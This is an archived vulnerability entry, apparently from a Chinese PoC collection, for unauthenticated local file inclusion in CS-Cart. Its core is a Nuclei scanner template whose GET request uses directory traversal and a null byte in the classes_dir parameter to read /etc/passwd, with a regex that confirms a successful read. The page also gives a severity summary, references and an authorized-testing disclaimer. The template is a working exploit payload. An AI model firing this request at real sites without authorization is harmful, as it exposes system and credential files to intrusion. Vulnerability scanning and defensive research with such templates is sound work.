---
title: 'cs-cart-unauthenticated-lfi: CS-Cart - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: cs-cart
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cs-cart-unauthenticated-lfi.yaml
biupoc_url: https://poc.biu.life/ti/P-nMUH5IEuabDyl2uyjM6O1dyVWLFvj88swBIe4WQd7XCLSYORQyXgE1aHZ-72ZEgm51dTk2ZWH87q5jJ-Js1O988mpQ74UBW8YlbaYOwiM9tw
references:
- https://www.exploit-db.com/exploits/48890
- https://medium.com/@mohammedgubran97/exploiting-cs-cart-lfi-to-root-payday-lab-walkthrough-3b3416af3c7e
- https://www.exploit-db.com/exploits/48891
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cs-cart-unauthenticated-lfi.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2006-2863
- https://s4e.io/tools/cs-cart-local-file-inclusion
- https://gist.github.com/momenbasel/a683e991c8758e62704a28a2b90f087e
---

# cs-cart-unauthenticated-lfi: CS-Cart - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/P-nMUH5IEuabDyl2uyjM6O1dyVWLFvj88swBIe4WQd7XCLSYORQyXgE1aHZ-72ZEgm51dTk2ZWH87q5jJ-Js1O988mpQ74UBW8YlbaYOwiM9tw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：cs-cart
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CS-Cart is vulnerable to local file inclusion because it allows remote unauthenticated attackers to access locally stored files and reveal their content.

## PoC

```yaml
id: cs-cart-unauthenticated-lfi

info:
  name: CS-Cart - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: CS-Cart is vulnerable to local file inclusion because it allows remote unauthenticated attackers to access locally stored files and reveal their content.
  reference:
    - https://cxsecurity.com/issue/WLB-2020100100
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: cscart,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/classes/phpmailer/class.cs_phpmailer.php?classes_dir=../../../../../../../../../../../etc/passwd%00"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100d8c6c7288879b24c25321d9195f762984562d2ace47cc842b167e0dd99ea31e9022100dff187408293f07f7063ad2be6c57e6a5ccb9faee24da9a776fc42deef95460d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cs-cart-unauthenticated-lfi-cs-cart-local-file-inclusion.yaml`](../../pocs/2025/2025_cs-cart-unauthenticated-lfi-cs-cart-local-file-inclusion.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/48890
- https://medium.com/@mohammedgubran97/exploiting-cs-cart-lfi-to-root-payday-lab-walkthrough-3b3416af3c7e
- https://www.exploit-db.com/exploits/48891
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cs-cart-unauthenticated-lfi.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2006-2863
- https://s4e.io/tools/cs-cart-local-file-inclusion
- https://gist.github.com/momenbasel/a683e991c8758e62704a28a2b90f087e
